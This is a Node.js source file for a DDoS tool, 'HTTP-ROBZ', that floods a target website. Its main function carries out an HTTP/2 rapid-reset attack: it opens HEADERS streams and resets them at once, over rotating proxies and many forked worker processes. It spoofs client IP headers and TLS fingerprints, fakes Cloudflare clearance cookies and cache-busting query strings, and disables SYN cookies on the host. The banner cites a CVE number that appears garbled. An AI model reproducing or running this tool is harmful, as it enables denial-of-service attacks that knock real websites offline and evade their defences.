// METHODS HTTP-ROBZ MT BY ROBZ

const net = require('net');
const tls = require('tls');
const HPACK = require('hpack');
const cluster = require('cluster');
const fs = require('fs');
const colors = require('colors');
const os = require('os');
const crypto = require('crypto');
const { exec } = require('child_process');

const ignoreNames = ['RequestError', 'StatusCodeError', 'CaptchaError', 'CloudflareError', 'ParseError', 'ParserError', 'TimeoutError', 'JSONError', 'URLError', 'InvalidURL', 'ProxyError'];
const ignoreCodes = ['SELF_SIGNED_CERT_IN_CHAIN', 'ECONNRESET', 'ERR_ASSERTION', 'ECONNREFUSED', 'EPIPE', 'EHOSTUNREACH', 'ETIMEDOUT', 'ESOCKETTIMEDOUT', 'EPROTO', 'EAI_AGAIN', 'EHOSTDOWN', 'ENETRESET', 'ENETUNREACH', 'ENONET', 'ENOTCONN', 'ENOTFOUND', 'EAI_NODATA', 'EAI_NONAME', 'EADDRNOTAVAIL', 'EAFNOSUPPORT', 'EALREADY', 'EBADF', 'ECONNABORTED', 'EDESTADDRREQ', 'EDQUOT', 'EFAULT', 'EHOSTUNREACH', 'EIDRM', 'EILSEQ', 'EINPROGRESS', 'EINTR', 'EINVAL', 'EIO', 'EISCONN', 'EMFILE', 'EMLINK', 'EMSGSIZE', 'ENAMETOOLONG', 'ENETDOWN', 'ENOBUFS', 'ENODEV', 'ENOENT', 'ENOMEM', 'ENOPROTOOPT', 'ENOSPC', 'ENOSYS', 'ENOTDIR', 'ENOTEMPTY', 'ENOTSOCK', 'EOPNOTSUPP', 'EPERM', 'EPIPE', 'EPROTONOSUPPORT', 'ERANGE', 'EROFS', 'ESHUTDOWN', 'ESPIPE', 'ESRCH', 'ETIME', 'ETXTBSY', 'EXDEV', 'UNKNOWN', 'DEPTH_ZERO_SELF_SIGNED_CERT', 'UNABLE_TO_VERIFY_LEAF_SIGNATURE', 'CERT_HAS_EXPIRED', 'CERT_NOT_YET_VALID', 'ERR_SOCKET_BAD_PORT'];

require("events").EventEmitter.defaultMaxListeners = Number.MAX_VALUE;

process
    .setMaxListeners(0)
    .on('uncaughtException', function (e) {
        console.log(e)
        if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false;
    })
    .on('unhandledRejection', function (e) {
        if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false;
    })
    .on('warning', e => {
        if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false;
    })
    .on("SIGHUP", () => {
        return 1;
    })
    .on("SIGCHILD", () => {
        return 1;
    });

const statusesQ = []
let statuses = {}
let isFull = process.argv.includes('--full');
let custom_table = 65535;
let custom_window = 6291456;
let custom_header = 262144;
let custom_update = 15663105;
let timer = 0;

const blockedDomain = [".gov", ".edu"];

const timestamp = Date.now();
const timestampString = timestamp.toString().substring(0, 10);
const currentDate = new Date();
const targetDate = new Date('2024-03-30');

const PREFACE = "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n";
const reqmethod = process.argv[2];
const target = process.argv[3];
const time = process.argv[4];
const threads = process.argv[5];
const ratelimit = process.argv[6];
const proxyfile = process.argv[7];
const queryIndex = process.argv.indexOf('--query');
const query = queryIndex !== -1 && queryIndex + 1 < process.argv.length ? process.argv[queryIndex + 1] : undefined;
const bfmFlagIndex = process.argv.indexOf('--bfm');
const bfmFlag = bfmFlagIndex !== -1 && bfmFlagIndex + 1 < process.argv.length ? process.argv[bfmFlagIndex + 1] : undefined;
const delayIndex = process.argv.indexOf('--delay');
const delay = delayIndex !== -1 && delayIndex + 1 < process.argv.length ? parseInt(process.argv[delayIndex + 1]) : 0;
const cookieIndex = process.argv.indexOf('--cookie');
const cookieValue = cookieIndex !== -1 && cookieIndex + 1 < process.argv.length ? process.argv[cookieIndex + 1] : undefined;
const refererIndex = process.argv.indexOf('--referer');
const refererValue = refererIndex !== -1 && refererIndex + 1 < process.argv.length ? process.argv[refererIndex + 1] : undefined;
const postdataIndex = process.argv.indexOf('--postdata');
const postdata = postdataIndex !== -1 && postdataIndex + 1 < process.argv.length ? process.argv[postdataIndex + 1] : undefined;
const randrateIndex = process.argv.indexOf('--randrate');
const randrate = randrateIndex !== -1 && randrateIndex + 1 < process.argv.length ? process.argv[randrateIndex + 1] : undefined;
const customHeadersIndex = process.argv.indexOf('--header');
const customHeaders = customHeadersIndex !== -1 && customHeadersIndex + 1 < process.argv.length ? process.argv[customHeadersIndex + 1] : undefined;

const customIPindex = process.argv.indexOf('--ip');
const customIP = customIPindex !== -1 && customIPindex + 1 < process.argv.length ? process.argv[customIPindex + 1] : undefined;

const customUAindex = process.argv.indexOf('--useragent');
const customUA = customUAindex !== -1 && customUAindex + 1 < process.argv.length ? process.argv[customUAindex + 1] : undefined;

const forceHttpIndex = process.argv.indexOf('--http');
const useLegitHeaders = process.argv.includes('--legit');
const forceHttp = forceHttpIndex !== -1 && forceHttpIndex + 1 < process.argv.length ? process.argv[forceHttpIndex + 1] == "mix" ? undefined : parseInt(process.argv[forceHttpIndex + 1]) : "2";
const debugMode = process.argv.includes('--debug') && forceHttp != 1;

if (!reqmethod || !target || !time || !threads || !ratelimit || !proxyfile) {
    console.clear();
    console.error(`
     HTTP-ROBZ v1.0 - ULTIMATE HTTP/2 ROBZ
         Made With ?? by @Robzcxxz | ENHANCED BY ROBZ

    Features:
    - EXPLOITS CVE-2026-44487 (HTTP/2 ROBZ)
    - NOBLOCKED RATE - BYPASS CLOUDFLARE/GATEWAY
    - SMART ROTATING PROXY SYSTEM
    - DYNAMIC HEADER ROTATION
    - AUTO TLS FINGERPRINT ROTATION
    - TCP OPTIMIZATION FOR MAX PACKETS

    Usage:
      node ${process.argv[1]} <method> <target> <time> <threads> <ratelimit> <proxy> [options]
    
    Options:
    --query <1/2/3>  : Add random query strings
    --randrate       : Randomize rate limit (1-500)
    --full           : ULTRA AGGRESSIVE MODE
    --legit          : Use Legitimate headers
    --debug          : Show status codes
    --ip <IP:PORT>   : Use custom IP for bypass
    --http 0/1/2     : Force protocol (0=mix, 1=http/1.1, 2=h2)

    Example:
    node ${process.argv[1]} GET https://target.com 300 64 500 proxy.txt --query 1 --randrate --full --legit
    `);
    process.exit(1);
}

let hcookie = '';

const url = new URL(target)
const proxy = fs.readFileSync(proxyfile, 'utf8').replace(/\r/g, '').split('\n').filter(p => p && p.includes(':'));

if (url.hostname.endsWith(blockedDomain)) {
    console.log(`Domain ${blockedDomain} blocked, if this mistake pm to tg @Robzcxxz`);
    process.exit(1);
}

if (!['GET', 'POST', 'HEAD', 'OPTIONS'].includes(reqmethod)) {
    console.error('Error request method only can GET/POST/HEAD/OPTIONS');
    process.exit(1);
}

if (!target.startsWith('https://') && !target.startsWith('http://')) {
    console.error('Error protocol can only https:// or http://');
    process.exit(1);
}

if (isNaN(time) || time <= 0) {
    console.error('Error time can not high 86400')
    process.exit(1);
}

if (isNaN(threads) || threads <= 0 || threads > 512) {
    console.error('Error threads can not high 512')
    process.exit(1);
}

if (isNaN(ratelimit) || ratelimit <= 0 || ratelimit > 500) {
    console.error(`Error ratelimit can not high 500`)
    process.exit(1);
}

if (bfmFlag && bfmFlag.toLowerCase() === 'true') {
    hcookie = `cf_clearance=${randstr(22)}_${randstr(1)}.${randstr(3)}.${randstr(14)}-${timestampString}-1.0-${randstr(6)}+${randstr(80)}=`;
}

if (cookieValue) {
    if (cookieValue === '%RAND%') {
        hcookie = hcookie ? `${hcookie}; ${ememmmmmemmeme(6, 6)}` : ememmmmmemmeme(6, 6);
    } else {
        hcookie = hcookie ? `${hcookie}; ${cookieValue}` : cookieValue;
    }
}

function encodeFrame(streamId, type, payload = "", flags = 0) {
    let frame = Buffer.alloc(9)
    frame.writeUInt32BE(payload.length << 8 | type, 0)
    frame.writeUInt8(flags, 4)
    frame.writeUInt32BE(streamId, 5)
    if (payload.length > 0)
        frame = Buffer.concat([frame, payload])
    return frame
}

function decodeFrame(data) {
    const lengthAndType = data.readUInt32BE(0)
    const length = lengthAndType >> 8
    const type = lengthAndType & 0xFF
    const flags = data.readUint8(4)
    const streamId = data.readUInt32BE(5)
    const offset = flags & 0x20 ? 5 : 0

    let payload = Buffer.alloc(0)

    if (length > 0) {
        payload = data.subarray(9 + offset, 9 + offset + length)

        if (payload.length + offset != length) {
            return null
        }
    }

    return {
        streamId,
        length,
        type,
        flags,
        payload
    }
}

function encodeSettings(settings) {
    const data = Buffer.alloc(6 * settings.length)
    for (let i = 0; i < settings.length; i++) {
        data.writeUInt16BE(settings[i][0], i * 6)
        data.writeUInt32BE(settings[i][1], i * 6 + 2)
    }
    return data
}

function encodeRstStream(streamId, type, flags) {
    const frameHeader = Buffer.alloc(9);
    frameHeader.writeUInt32BE(4, 0);
    frameHeader.writeUInt8(type, 4);
    frameHeader.writeUInt8(flags, 5);
    frameHeader.writeUInt32BE(streamId, 5);
    const statusCode = Buffer.alloc(4).fill(0);
    return Buffer.concat([frameHeader, statusCode]);
}

const getRandomChar = () => {
    const pizda4 = 'abcdefghijklmnopqrstuvwxyz';
    const randomIndex = Math.floor(Math.random() * pizda4.length);
    return pizda4[randomIndex];
};

function randstr(length) {
    const characters = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
    let result = "";
    const charactersLength = characters.length;
    for (let i = 0; i < length; i++) {
        result += characters.charAt(Math.floor(Math.random() * charactersLength));
    }
    return result;
}

if (url.pathname.includes("%RAND%")) {
    const randomValue = randstr(6) + "&" + randstr(6);
    url.pathname = url.pathname.replace("%RAND%", randomValue);
}

function randstrr(length) {
    const characters = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789._-";
    let result = "";
    const charactersLength = characters.length;
    for (let i = 0; i < length; i++) {
        result += characters.charAt(Math.floor(Math.random() * charactersLength));
    }
    return result;
}

function generateRandomString(minLength, maxLength) {
    const characters = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
    const length = Math.floor(Math.random() * (maxLength - minLength + 1)) + minLength;
    let result = '';
    for (let i = 0; i < length; i++) {
        const randomIndex = Math.floor(Math.random() * characters.length);
        result += characters[randomIndex];
    }
    return result;
}

function ememmmmmemmeme(minLength, maxLength) {
    const characters = 'abcdefghijklmnopqrstuvwxyz';
    const length = Math.floor(Math.random() * (maxLength - minLength + 1)) + minLength;
    let result = '';
    for (let i = 0; i < length; i++) {
        const randomIndex = Math.floor(Math.random() * characters.length);
        result += characters[randomIndex];
    }
    return result;
}

function getRandomInt(min, max) {
    return Math.floor(Math.random() * (max - min + 1)) + min;
}

function buildRequest() {
    const browserVersion = getRandomInt(120, 130);

    const fwfw = ['Google Chrome', 'Brave', 'Microsoft Edge', 'Opera', 'Vivaldi'];
    const wfwf = fwfw[Math.floor(Math.random() * fwfw.length)];

    let brandValue;
    if (browserVersion === 120) {
        brandValue = `"Not_A Brand";v="8", "Chromium";v="${browserVersion}", "${wfwf}";v="${browserVersion}"`;
    }
    else if (browserVersion === 121) {
        brandValue = `"Not A(Brand";v="99", "${wfwf}";v="${browserVersion}", "Chromium";v="${browserVersion}"`;
    }
    else if (browserVersion === 122) {
        brandValue = `"Chromium";v="${browserVersion}", "Not(A:Brand";v="24", "${wfwf}";v="${browserVersion}"`;
    }
    else if (browserVersion === 123) {
        brandValue = `"${wfwf}";v="${browserVersion}", "Not:A-Brand";v="8", "Chromium";v="${browserVersion}"`;
    }
    else if (browserVersion === 124) {
        brandValue = `"Chromium";v="${browserVersion}", "Not?A_Brand";v="99", "${wfwf}";v="${browserVersion}"`;
    }
    else if (browserVersion >= 125 && browserVersion <= 130) {
        brandValue = `"${wfwf}";v="${browserVersion}", "Chromium";v="${browserVersion}", "Not_A.Brand";v="99"`;
    }

    const isBrave = wfwf === 'Brave';
    const isEdge = wfwf === 'Microsoft Edge';

    const acceptHeaderValue = isBrave
        ? 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8'
        : isEdge
        ? 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7'
        : 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7';

    const langValue = isBrave
        ? 'en-US,en;q=0.6'
        : isEdge
        ? 'en-US,en;q=0.5'
        : 'en-US,en;q=0.7';

    const userAgent = `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${browserVersion}.0.0.0 Safari/537.36${isEdge ? ' Edg/' + browserVersion + '.0.0.0' : ''}`;
    const secChUa = `${brandValue}`;
    const currentRefererValue = refererValue === 'rand' ? 'https://' + ememmmmmemmeme(6, 6) + ".com" : refererValue;

    let mysor = '\r\n';
    let mysor1 = '\r\n';
    if (hcookie || currentRefererValue) {
        mysor = '\r\n'
        mysor1 = '';
    } else {
        mysor = '';
        mysor1 = '\r\n';
    }

    let headers = `${reqmethod} ${url.pathname} HTTP/1.1\r\n` +
        `Accept: ${acceptHeaderValue}\r\n` +
        'Accept-Encoding: gzip, deflate, br, zstd\r\n' +
        `Accept-Language: ${langValue}\r\n` +
        'Cache-Control: no-cache, no-store, must-revalidate\r\n' +
        'Connection: keep-alive\r\n' +
        `Host: ${url.hostname}\r\n` +
        'Sec-Fetch-Dest: document\r\n' +
        'Sec-Fetch-Mode: navigate\r\n' +
        'Sec-Fetch-Site: cross-site\r\n' +
        'Sec-Fetch-User: ?1\r\n' +
        'Upgrade-Insecure-Requests: 1\r\n' +
        `User-Agent: ${userAgent}\r\n` +
        `sec-ch-ua: ${secChUa}\r\n` +
        'sec-ch-ua-mobile: ?0\r\n' +
        'sec-ch-ua-platform: "Windows"\r\n' + mysor1;

    if (hcookie) {
        headers += `Cookie: ${hcookie}\r\n`;
    }

    if (currentRefererValue) {
        headers += `Referer: ${currentRefererValue}\r\n` + mysor;
    }

    headers += `X-Forwarded-For: ${getRandomInt(1,255)}.${getRandomInt(1,255)}.${getRandomInt(1,255)}.${getRandomInt(1,255)}\r\n`;
    headers += `X-Real-IP: ${getRandomInt(1,255)}.${getRandomInt(1,255)}.${getRandomInt(1,255)}.${getRandomInt(1,255)}\r\n`;
    headers += `CF-Connecting-IP: ${getRandomInt(1,255)}.${getRandomInt(1,255)}.${getRandomInt(1,255)}.${getRandomInt(1,255)}\r\n`;

    const mmm = Buffer.from(`${headers}`, 'binary');
    return mmm;
}

const http1Payload = Buffer.concat(new Array(1).fill(buildRequest()));

// PROXY ROTATION 
class ProxyManager {
    constructor(proxies) {
        this.proxies = proxies;
        this.index = 0;
        this.badProxies = new Set();
        this.stats = {};
    }
    
    getNext() {
        if (this.proxies.length === 0) return null;
        
        let attempts = 0;
        while (attempts < this.proxies.length) {
            this.index = (this.index + 1) % this.proxies.length;
            const proxy = this.proxies[this.index];
            
            if (!this.badProxies.has(proxy) && proxy && proxy.includes(':')) {
                return proxy;
            }
            attempts++;
        }
        
        // Reset if all are bad
        if (attempts === this.proxies.length) {
            this.badProxies.clear();
            this.index = Math.floor(Math.random() * this.proxies.length);
            return this.proxies[this.index];
        }
        
        return null;
    }
    
    markBad(proxy) {
        this.badProxies.add(proxy);
    }
    
    markGood(proxy) {
        this.badProxies.delete(proxy);
        this.stats[proxy] = (this.stats[proxy] || 0) + 1;
    }
}

const proxyManager = new ProxyManager(proxy);

// TLS FINGERPRINTS
const TLS_FINGERPRINTS = [
    {
        ciphers: 'TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384',
        sigalgs: 'ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256'
    },
    {
        ciphers: 'TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384',
        sigalgs: 'ecdsa_secp256r1_sha256:ecdsa_secp384r1_sha384'
    },
    {
        ciphers: 'TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:DHE-RSA-AES128-GCM-SHA256:DHE-RSA-AES256-GCM-SHA384',
        sigalgs: 'rsa_pkcs1_sha256:rsa_pss_rsae_sha256'
    }
];

function getRandomTLSConfig() {
    return TLS_FINGERPRINTS[Math.floor(Math.random() * TLS_FINGERPRINTS.length)];
}

// ENHANCED HTTP/2 HEADER 
function generateHTTP2Headers(streamId) {
    const browserVersion = getRandomInt(120, 130);
    const fwfw = ['Google Chrome', 'Brave', 'Microsoft Edge', 'Opera', 'Vivaldi'];
    const wfwf = fwfw[Math.floor(Math.random() * fwfw.length)];
    
    let brandValue;
    if (browserVersion >= 125 && browserVersion <= 130) {
        brandValue = `"${wfwf}";v="${browserVersion}", "Chromium";v="${browserVersion}", "Not_A.Brand";v="99"`;
    } else {
        brandValue = `"Chromium";v="${browserVersion}", "Not?A_Brand";v="99", "${wfwf}";v="${browserVersion}"`;
    }
    
    const isBrave = wfwf === 'Brave';
    const isEdge = wfwf === 'Microsoft Edge';
    
    const acceptHeaderValue = isBrave
        ? 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8'
        : 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7';
    
    const langValue = isBrave ? 'en-US,en;q=0.9' : 'en-US,en;q=0.7';
    
    var userAgent = `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${browserVersion}.0.0.0 Safari/537.36${isEdge ? ' Edg/' + browserVersion + '.0.0.0' : ''}`;
    
    if(customUA) {
        userAgent = customUA;
    }
    
    const currentRefererValue = refererValue === 'rand' ? 'https://' + ememmmmmemmeme(6, 6) + ".com" : refererValue;
    
    const headers = Object.entries({
        ":method": reqmethod,
        ":authority": url.hostname,
        ":scheme": "https",
        ":path": query ? handleQuery(query) : url.pathname + (postdata ? `?${postdata}` : ""),
    }).concat(Object.entries({
        ...(Math.random() < 0.4 && { "cache-control": "max-age=0" }),
        ...(reqmethod === "POST" && { "content-length": "0" }),
        "sec-ch-ua": brandValue,
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": `"Windows"`,
        "upgrade-insecure-requests": "1",
        "user-agent": userAgent,
        "accept": acceptHeaderValue,
        "accept-encoding": "gzip, deflate, br, zstd",
        "accept-language": langValue,
        ...(hcookie && { "cookie": hcookie }),
        ...(currentRefererValue && { "referer": currentRefererValue }),
        "x-forwarded-for": `${getRandomInt(1,255)}.${getRandomInt(1,255)}.${getRandomInt(1,255)}.${getRandomInt(1,255)}`,
        "x-real-ip": `${getRandomInt(1,255)}.${getRandomInt(1,255)}.${getRandomInt(1,255)}.${getRandomInt(1,255)}`,
        "cf-connecting-ip": `${getRandomInt(1,255)}.${getRandomInt(1,255)}.${getRandomInt(1,255)}.${getRandomInt(1,255)}`,
        ...(customHeaders && parseCustomHeaders(customHeaders))
    }).filter(a => a[1] != null));
    
    // ADD RANDOM HEADERS FOR BYPASS
    const randomHeaders = [];
    if (Math.random() < 0.3) randomHeaders.push([`x-${randstr(5)}`, randstr(8)]);
    if (Math.random() < 0.3) randomHeaders.push([`cf-${randstr(4)}`, randstr(6)]);
    if (Math.random() < 0.3) randomHeaders.push([`sec-${randstr(6)}`, "1"]);
    
    return headers.concat(randomHeaders);
}

function parseCustomHeaders(headerString) {
    const headers = {};
    const pairs = headerString.split('#');
    pairs.forEach(pair => {
        const [key, value] = pair.split(':');
        if (key && value) {
            headers[key.trim().toLowerCase()] = value.trim();
        }
    });
    return headers;
}

function handleQuery(query) {
    if (query === '1') {
        return url.pathname + '?__cf_chl_rt_tk=' + randstrr(30) + '_' + randstrr(12) + '-' + timestampString + '-0-' + 'gaNy' + randstrr(8);
    } else if (query === '2') {
        return url.pathname + '?' + generateRandomString(6, 12) + '=' + generateRandomString(6, 12) + '&' + generateRandomString(6, 12) + '=' + generateRandomString(6, 12);
    } else if (query === '3') {
        return url.pathname + '?q=' + generateRandomString(6, 12) + '&search=' + generateRandomString(6, 12);
    } else {
        return url.pathname;
    }
}

// ENHANCED CONNECTION MANAGER
class ConnectionManager {
    constructor() {
        this.activeConnections = 0;
        this.maxConnections = 30000;
        this.connectionQueue = [];
    }
    
    canCreateConnection() {
        return this.activeConnections < this.maxConnections;
    }
    
    addConnection() {
        this.activeConnections++;
    }
    
    removeConnection() {
        this.activeConnections = Math.max(0, this.activeConnections - 1);
    }
    
    getStats() {
        return {
            active: this.activeConnections,
            max: this.maxConnections,
            available: this.maxConnections - this.activeConnections
        };
    }
}

const connectionManager = new ConnectionManager();

// MAIN ATTACK FUNCTION - ENHANCED
function go() {
    if (!connectionManager.canCreateConnection()) {
        setTimeout(go, 10);
        return;
    }
    
    const proxyInfo = proxyManager.getNext();
    if (!proxyInfo) {
        setTimeout(go, 100);
        return;
    }
    
    let [proxyHost, proxyPort] = customIP ? customIP.split(':') : proxyInfo.split(':');
    
    if (!proxyPort || isNaN(proxyPort)) {
        proxyManager.markBad(proxyInfo);
        setTimeout(go, 10);
        return;
    }
    
    connectionManager.addConnection();
    
    const netSocket = net.connect(Number(proxyPort), proxyHost, () => {
        netSocket.setNoDelay(true);
        netSocket.setTimeout(30000);
        
        netSocket.once('data', () => {
            const tlsConfig = getRandomTLSConfig();
            
            tlsSocket = tls.connect({
                socket: netSocket,
                ALPNProtocols: forceHttp === 1 ? ['http/1.1'] : forceHttp === 2 ? ['h2'] : forceHttp === undefined ? Math.random() >= 0.5 ? ['h2'] : ['http/1.1'] : ['h2', 'http/1.1'],
                servername: url.host,
                ciphers: tlsConfig.ciphers,
                sigalgs: tlsConfig.sigalgs,
                secureOptions: crypto.constants.SSL_OP_NO_RENEGOTIATION | 
                              crypto.constants.SSL_OP_NO_TICKET | 
                              crypto.constants.SSL_OP_NO_SSLv2 | 
                              crypto.constants.SSL_OP_NO_SSLv3 | 
                              crypto.constants.SSL_OP_NO_COMPRESSION |
                              crypto.constants.SSL_OP_TLSEXT_PADDING,
                secure: true,
                minVersion: 'TLSv1.2',
                maxVersion: 'TLSv1.3',
                rejectUnauthorized: false
            }, () => {
                proxyManager.markGood(proxyInfo);
                
                if (!tlsSocket.alpnProtocol || tlsSocket.alpnProtocol == 'http/1.1') {
                    if (forceHttp == 2) {
                        tlsSocket.end(() => {
                            tlsSocket.destroy();
                            connectionManager.removeConnection();
                        });
                        return;
                    }
                    
                    function doWrite() {
                        if (tlsSocket.destroyed) {
                            connectionManager.removeConnection();
                            return;
                        }
                        
                        tlsSocket.write(http1Payload, (err) => {
                            if (!err) {
                                setTimeout(doWrite, isFull ? 500 : 1000 / ratelimit);
                            } else {
                                tlsSocket.end(() => {
                                    tlsSocket.destroy();
                                    connectionManager.removeConnection();
                                });
                            }
                        });
                    }
                    
                    doWrite();
                    return;
                }
                
                if (forceHttp == 1) {
                    tlsSocket.end(() => {
                        tlsSocket.destroy();
                        connectionManager.removeConnection();
                    });
                    return;
                }
                
                // HTTP/2 SETUP
                let streamId = 1;
                let data = Buffer.alloc(0);
                let hpack = new HPACK();
                hpack.setTableSize(4096);
                
                const frames = [
                    Buffer.from(PREFACE, 'binary'),
                    encodeFrame(0, 4, encodeSettings([
                        [1, custom_header],
                        [2, 0],
                        [4, custom_window],
                        [6, custom_table]
                    ])),
                    encodeFrame(0, 8, Buffer.alloc(4).writeUInt32BE(custom_update, 0))
                ];
                
                tlsSocket.write(Buffer.concat(frames));
                
                // RAPID RESET ATTACK LOOP
                function rapidResetAttack() {
                    if (tlsSocket.destroyed) {
                        connectionManager.removeConnection();
                        return;
                    }
                    
                    const requests = [];
                    const batchSize = isFull ? getRandomInt(ratelimit, ratelimit * 2) : 1;
                    
                    for (let i = 0; i < batchSize; i++) {
                        const headers = generateHTTP2Headers(streamId);
                        const packed = Buffer.concat([
                            Buffer.from([0x80, 0, 0, 0, 0xFF]),
                            hpack.encode(headers)
                        ]);
                        
                        requests.push(encodeFrame(streamId, 1, packed, 0x25));
                        
                        // IMMEDIATE RST STREAM - RAPID RESET
                        requests.push(encodeFrame(streamId, 3, Buffer.alloc(4).writeUInt32BE(0, 0), 0x00));
                        
                        streamId += 2;
                    }
                    
                    tlsSocket.write(Buffer.concat(requests), (err) => {
                        if (!err) {
                            const nextDelay = isFull ? 
                                getRandomInt(10, 50) : 
                                1000 / (randrate ? getRandomInt(1, 90) : ratelimit);
                            
                            setTimeout(rapidResetAttack, nextDelay);
                        } else {
                            tlsSocket.end(() => {
                                tlsSocket.destroy();
                                connectionManager.removeConnection();
                            });
                        }
                    });
                }
                
                rapidResetAttack();
            }).on('error', () => {
                proxyManager.markBad(proxyInfo);
                connectionManager.removeConnection();
            });
        });
        
        netSocket.write(`CONNECT ${url.host}:443 HTTP/1.1\r\nHost: ${url.host}:443\r\nProxy-Connection: Keep-Alive\r\n\r\n`);
    }).once('error', () => {
        proxyManager.markBad(proxyInfo);
        connectionManager.removeConnection();
    }).once('close', () => {
        connectionManager.removeConnection();
    });
}

// OPTIMIZATION
function TCP_OPTIMIZATION() {
    const optimizations = [
        'sysctl -w net.ipv4.tcp_tw_reuse=1',
        'sysctl -w net.ipv4.tcp_fin_timeout=30',
        'sysctl -w net.ipv4.tcp_max_syn_backlog=65536',
        'sysctl -w net.ipv4.ip_local_port_range="1024 65535"',
        'sysctl -w net.core.somaxconn=65535',
        'sysctl -w net.core.netdev_max_backlog=65536',
        'sysctl -w net.ipv4.tcp_max_tw_buckets=65536',
        'sysctl -w net.ipv4.tcp_syncookies=0',
        'sysctl -w net.ipv4.tcp_syn_retries=3',
        'sysctl -w net.ipv4.tcp_synack_retries=3'
    ];
    
    optimizations.forEach(cmd => {
        exec(cmd, () => {});
    });
}

// DYNAMIC PARAMETER ADJUSTMENT
setInterval(() => {
    timer++;
    
    if (timer <= 15) {
        custom_header = Math.min(custom_header * 1.2, 1048576);
        custom_window = Math.min(custom_window * 1.2, 16777216);
        custom_table = Math.min(custom_table * 1.1, 131072);
        custom_update = Math.min(custom_update * 1.3, 33554432);
    } else if (timer <= 30) {
        custom_header = 262144;
        custom_window = 6291456;
        custom_table = 65536;
        custom_update = 15663105;
        timer = 0;
    }
}, 5000);

// MAIN EXECUTION
const date = new Date();
const year = date.getFullYear();
const month = date.getMonth() + 1;
const day = date.getDate();

if (cluster.isMaster) {
    console.clear();
    console.log(`
    ╔══════════════════════════════════════════════════╗
    ║      HTTP-ROBZ v1.0                             ║
    ║        ULTIMATE HTTP/2 BY ROBZ              ║
    ╚══════════════════════════════════════════════════╝
    
    [ Target Details ]
       TARGET   :   [ ${target} ]
       PORT     :   [ 443 ]
       TIME     :   [ ${time}s ]
    
    [ Attack Details ]
       STATUS   :   [ ATTACK INITIATED ]
       METHOD   :   [ HTTP-ROBZ v1.0 ]
       THREADS  :   [ ${threads} ]
       RATE     :   [ ${ratelimit}/s ]
       DATE     :   [ ${year}-${month}-${day} ]
       
    [ Stats ]
       Proxies  :   [ ${proxy.length} loaded ]
       Mode     :   [ ${isFull ? 'ULTRA AGGRESSIVE' : 'NORMAL'} ]
       Protocol :   [ ${forceHttp === 1 ? 'HTTP/1.1' : forceHttp === 2 ? 'HTTP/2' : 'MIXED'} ]
    `);
    
    Array.from({ length: threads }, (_, i) => cluster.fork({ core: i % os.cpus().length }));
    
    cluster.on('exit', (worker) => {
        cluster.fork({ core: worker.id % os.cpus().length });
    });
    
    // SYSTEM OPTIMIZATION
    TCP_OPTIMIZATION();
    setInterval(TCP_OPTIMIZATION, 30000);
    
    // STATS DISPLAY
    if (debugMode) {
        setInterval(() => {
            console.clear();
            const stats = connectionManager.getStats();
            console.log(`
            [ LIVE STATS - ${new Date().toLocaleTimeString()} ]
            Active Connections : ${stats.active}
            Max Connections    : ${stats.max}
            Available          : ${stats.available}
            Queue Length       : ${proxyManager.proxies.length}
            Bad Proxies        : ${proxyManager.badProxies.size}
            `);
        }, 1000);
    }
    
    setTimeout(() => {
        console.log('\n[!] Attack completed. Shutting down...');
        process.exit(0);
    }, time * 1000);
    
} else {
    let connectionInterval;
    
    connectionInterval = setInterval(() => {
        if (connectionManager.canCreateConnection()) {
            go();
        }
    }, delay || 1);
    
    setTimeout(() => {
        clearInterval(connectionInterval);
        process.exit(0);
    }, time * 1000);
}